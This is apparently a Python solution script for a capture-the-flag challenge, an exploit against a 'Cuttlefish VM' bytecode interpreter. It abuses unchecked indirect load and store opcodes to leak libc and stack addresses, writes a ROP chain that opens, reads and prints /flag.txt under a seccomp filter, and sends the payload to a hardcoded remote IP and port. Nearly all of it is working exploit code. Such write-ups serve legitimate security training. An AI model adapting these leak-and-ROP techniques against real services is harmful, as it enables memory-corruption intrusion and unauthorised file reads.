#!/usr/bin/env python3
"""Cuttlefish VM exploit.

VM opcode 0x30 (load_ind) / 0x31 (store_ind) use regs[src] as an
unchecked index into rsp+0x40+idx*8, so indices 33..93 reach the
canary, saved registers, return address and the caller's stack.
The program leaks libc base (idx 45, return addr - 0x29d90) and a
stack pointer (idx 37, argv ptr - 0x2b8 on the remote), builds a
ROP chain on the stack (starting at idx 39 = VM return address),
then returns into it. Seccomp allows close/openat/read/write/exit.
fd 3..6 are closed first so openat("/flag.txt") deterministically
returns fd 3.
"""
import re
import socket
import struct

HOST, PORT = "20.207.193.56", 9103

def imm(r, v): return bytes([0x10, r]) + struct.pack("<Q", v & ((1 << 64) - 1))
def mov(d, s): return bytes([0x11, d, s])
def add(d, s): return bytes([0x12, d, s])
def sub(d, s): return bytes([0x13, d, s])
def load_ind(d, s): return bytes([0x30, d, s])
def store_ind(ir, vr): return bytes([0x31, ir, vr])
def halt(): return bytes([0x15])

POP_RDI, POP_RSI, POP_RDX_R12, POP_RAX, SYSCALL_RET = 0x2A3E5, 0x2BE51, 0x11F277, 0x45E40, 0x91206

def build():
    prog = b""
    # r4 = libc base, r5 = rsp_vm, r6 = path ptr (mem[0]), r7 = buf ptr (mem[2])
    prog += imm(0, 45); prog += load_ind(1, 0); prog += imm(2, 0x29D90); prog += sub(1, 2); prog += mov(4, 1)
    prog += imm(0, 37); prog += load_ind(1, 0); prog += imm(2, 0x2B8); prog += sub(1, 2); prog += mov(5, 1)
    prog += mov(6, 5); prog += imm(2, 0x40); prog += add(6, 2)
    prog += mov(7, 5); prog += imm(2, 0x50); prog += add(7, 2)
    for idx, q in [(0, struct.unpack("<Q", b"/flag.tx")[0]),
                   (1, struct.unpack("<Q", b"t\x00\x00\x00\x00\x00\x00\x00")[0])]:
        prog += imm(0, idx); prog += imm(1, q); prog += store_ind(0, 1)

    idx = 39
    def eg(off):
        nonlocal idx, prog
        prog += imm(0, idx); prog += mov(1, 4); prog += imm(2, off); prog += add(1, 2); prog += store_ind(0, 1); idx += 1
    def ei(v):
        nonlocal idx, prog
        prog += imm(0, idx); prog += imm(1, v); prog += store_ind(0, 1); idx += 1
    def er(r):
        nonlocal idx, prog
        prog += imm(0, idx); prog += mov(1, r); prog += store_ind(0, 1); idx += 1

    for fd in (3, 4, 5, 6):  # make openat return fd 3
        eg(POP_RDI); ei(fd); eg(POP_RAX); ei(3); eg(SYSCALL_RET)
    eg(POP_RDI); ei(-100); eg(POP_RSI); er(6); eg(POP_RDX_R12); ei(0); ei(0)
    eg(POP_RAX); ei(257); eg(SYSCALL_RET)                      # openat
    eg(POP_RDI); ei(3); eg(POP_RSI); er(7); eg(POP_RDX_R12); ei(0x100); ei(0)
    eg(POP_RAX); ei(0); eg(SYSCALL_RET)                         # read
    eg(POP_RDI); ei(1); eg(POP_RSI); er(7); eg(POP_RDX_R12); ei(0x100); ei(0)
    eg(POP_RAX); ei(1); eg(SYSCALL_RET)                         # write
    eg(POP_RAX); ei(60); eg(POP_RDI); ei(0); eg(SYSCALL_RET)     # exit
    prog += halt()
    return prog

def main():
    prog = build()
    with socket.create_connection((HOST, PORT), timeout=10) as s:
        s.settimeout(10)
        s.sendall(struct.pack("<I", len(prog)) + prog)
        data = b""
        while True:
            chunk = s.recv(4096)
            if not chunk:
                break
            data += chunk
    m = re.search(rb"[A-Za-z0-9_]+\{[^}]*\}", data)
    print(m.group(0).decode() if m else data[:500])

if __name__ == "__main__":
    main()
